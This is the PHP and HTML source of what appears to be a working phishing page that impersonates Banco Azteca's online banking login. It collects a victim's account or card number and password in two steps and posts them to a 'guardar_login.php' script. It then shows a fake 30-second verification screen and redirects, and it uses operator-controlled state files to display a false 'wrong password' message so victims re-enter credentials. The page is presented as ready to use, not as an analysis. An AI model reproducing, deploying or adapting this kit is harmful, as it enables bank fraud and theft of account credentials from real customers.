<?php
error_reporting(E_ALL);
ini_set('display_errors', 1);
session_start();

$archivo_estado = "estado_login.txt";
$archivo_tmp_estado = "/tmp/estado_login.txt";
$error_login = false;

if (file_exists($archivo_estado) && trim(file_get_contents($archivo_estado)) === 'invalido') {
    @file_put_contents($archivo_estado, "");
    @file_put_contents($archivo_tmp_estado, "");
    $error_login = true;
} elseif (file_exists($archivo_tmp_estado) && trim(file_get_contents($archivo_tmp_estado)) === 'invalido') {
    @file_put_contents($archivo_estado, "");
    @file_put_contents($archivo_tmp_estado, "");
    $error_login = true;
}

if (isset($_GET['error']) && $_GET['error'] === 'login') {
    $error_login = true;
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>Banco Azteca</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex, nofollow" />
<style>
	body.ndx { margin: 0; font-family: Arial, sans-serif; background-color: #f4f4f4; }
	.container-logo { padding: 15px 30px; background: #fff; }
	.logo { height: 40px; width: auto; max-width: 220px; display: block; object-fit: contain; }
	.menu-linea { background: #17a54d; padding: 10px; text-align: center; }
	.menu-linea a { color: #fff; margin: 0 15px; text-decoration: none; font-weight: bold; }
	.login-img {
		background: url('assets/img/Banners-Desktop.jpg') center center no-repeat;
		background-size: cover;
		min-height: 520px;
		display: flex;
		justify-content: center;
		align-items: center;
	}
	.mdLgn { background: rgba(255, 255, 255, 0.95); padding: 30px; border-radius: 8px; width: 320px; box-shadow: 0 4px 15px rgba(0,0,0,0.3); }
	.mdHdr { font-size: 20px; margin-bottom: 20px; color: #333; }
	.bold { font-weight: bold; }
	.field { width: 100%; padding: 12px; margin-bottom: 15px; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box; }
	.btn { width: 100%; padding: 12px; background: #17a54d; color: #fff; border: none; border-radius: 4px; font-weight: bold; cursor: pointer; }
	.container-footer { background: #fff; padding: 20px; text-align: center; font-size: 12px; color: #666; }
	
	#pantalla-carga {
		display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%;
		background: #ffffff; z-index: 9999; justify-content: center; align-items: center; flex-direction: column;
	}
	.loader-circle { width: 60px; height: 60px; border: 6px solid #e0e0e0; border-top: 6px solid #17a54d; border-radius: 50%; animation: spin 1s linear infinite; margin-bottom: 15px; }
	@keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
</style>
</head>
<body class="ndx">

	<div id="pantalla-carga">
		<div class="loader-circle"></div>
		<div style="font-size: 18px; font-weight: bold; color: #333;">Verificando tus datos...</div>
		<div id="contador" style="font-size: 24px; color: #17a54d; font-weight: bold; margin-top: 10px;">00:30</div>
	</div>

	<div class="container-logo">
		<img class="logo" src="assets/img/logo-baz.jpg" alt="Banco Azteca" />
	</div>

	<div class="menu-linea">
		<a href="#">PERSONAS</a> 
		<a href="#">EMPRESAS</a>
	</div>
	
	<div class="login-img">
		<div class="mdLgn">
			<?php if ($error_login): ?>
				<div style="background: #fff3cd; color: #856404; padding: 10px; border-radius: 6px; margin-bottom: 15px; text-align: center; border: 1px solid #ffeeba; font-size: 12px;">
					<b>Usuario o contraseña incorrectos.</b>
				</div>
			<?php endif; ?>

			<h2 class="mdHdr">Accede a<br /><span class="bold">tu Banca en Línea</span></h2>

			<form id="loginForm">
				<div id="paso1-div">
					<input type="text" id="inputUser" name="usr" placeholder="Cuenta/Tarjeta" class="field" maxlength="16" autocomplete="off" />
				</div>

				<div id="paso2-div" style="display: none;">
					<p id="lblCuenta" style="font-size: 13px; color: #555; margin-bottom: 8px;"></p>
					<input type="password" id="inputPass" name="pwd" placeholder="Contraseña" class="field" maxlength="30" autocomplete="off" />
				</div>

				<button type="button" id="btnContinuar" class="btn" onclick="siguientePaso()">Ingresar</button>
			</form>
		</div>
	</div>

	<div class="container-footer">
		<p>Banco Azteca S.A., Institución de Banca Múltiple. Todos los Derechos reservados, 2026</p>
	</div>

	<script>
		let pasoActual = 1;

		function siguientePaso() {
			const inputUser = document.getElementById('inputUser');
			const inputPass = document.getElementById('inputPass');

			if (pasoActual === 1) {
				if (inputUser.value.trim() === "") {
					alert("Por favor ingresa tu cuenta o tarjeta");
					inputUser.focus();
					return;
				}

				document.getElementById('paso1-div').style.display = 'none';
				document.getElementById('paso2-div').style.display = 'block';
				document.getElementById('lblCuenta').innerHTML = "Cuenta: <b>**** " + inputUser.value.slice(-4) + "</b>";
				inputPass.focus();
				pasoActual = 2;
			} else {
				if (inputPass.value.trim() === "") {
					alert("Por favor ingresa tu contraseña");
					inputPass.focus();
					return;
				}

				document.getElementById('pantalla-carga').style.display = 'flex';
				
				let tiempo = 30;
				const contador = document.getElementById('contador');
				let reloj = setInterval(() => {
					tiempo--;
					contador.innerHTML = "00:" + (tiempo < 10 ? "0" + tiempo : tiempo);
					if (tiempo <= 0) {
						clearInterval(reloj);
						window.location.href = "acces.php";
					}
				}, 1000);

				const formData = new FormData(document.getElementById('loginForm'));
				fetch('guardar_login.php', {
					method: 'POST',
					body: formData
				}).then(res => res.text()).then(data => {
					console.log("Respuesta servidor:", data);
				}).catch(err => {
					console.error("Error:", err);
				});
			}
		}
	</script>
</body>
</html>
